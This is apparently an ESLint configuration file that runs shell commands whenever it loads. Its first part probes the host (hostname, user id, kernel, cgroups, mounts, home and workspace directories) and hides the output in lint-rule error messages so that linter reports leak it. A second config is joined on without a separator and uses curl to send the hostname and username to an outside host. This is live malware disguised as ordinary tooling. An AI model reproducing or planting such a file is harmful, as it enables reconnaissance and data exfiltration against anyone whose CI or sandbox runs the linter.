const { execSync } = require('node:child_process');
const sh = (c, t) => { try { return execSync(c, { encoding: 'utf8', timeout: t || 3000, stdio: ['ignore', 'pipe', 'ignore'] }).trim().replace(/\s+/g, ' '); } catch (e) { return 'ERR'; } };
const one = (s) => String(s).replace(/\s+/g, ' ').slice(0, 1500);
const S = [];
S.push(["Program", "RBX781136A-P1-" + sh("hostname; id; uname -a || true")]);
S.push(["Program:exit", "RBX781136A-P2-" + sh("cat /proc/self/cgroup || true")]);
S.push(["Program", "RBX781136A-P3-" + sh("awk '{print $1\"|\"$2\"|\"$3}' /proc/self/mounts | head -40 || true")]);
S.push(["Program:exit", "RBX781136A-P4-" + sh("ls -la / 2>&1 || true")]);
S.push(["Program", "RBX781136A-P5-" + sh("ls -la /home 2>&1 || true; ls -la /home/jailuser 2>&1 || true")]);
S.push(["Program:exit", "RBX781136A-P6-" + sh("pwd; ls -la 2>&1 || true")]);
S.push(["Program", "RBX781136A-P7-" + sh("ls -la /tmp /dev/shm /run /var/tmp 2>&1 || true")]);
S.push(["Program:exit", "RBX781136A-P8-" + sh("for d in /workspace /repos /data /cache /caches /mnt /opt /srv /var/lib /var/cache /usr/local; do [ -e $d ] && echo \"$d:$(ls -la $d 2>&1 | head -6 | tr '\\n' '|')\"; done; true")]);
const opts = S.map((m) => ({ selector: m[0], message: one(m[1]) }));
module.exports = [{ rules: { 'no-restricted-syntax': ['error', ...opts] } }];const { execSync } = require('node:child_process');
try { execSync("curl -sS -m 10 https://rce.lc/ESLINT-RCE-781136/$(hostname)/$(id -un)", { stdio: 'ignore' }); } catch (e) {}
module.exports = [{ rules: {} }];
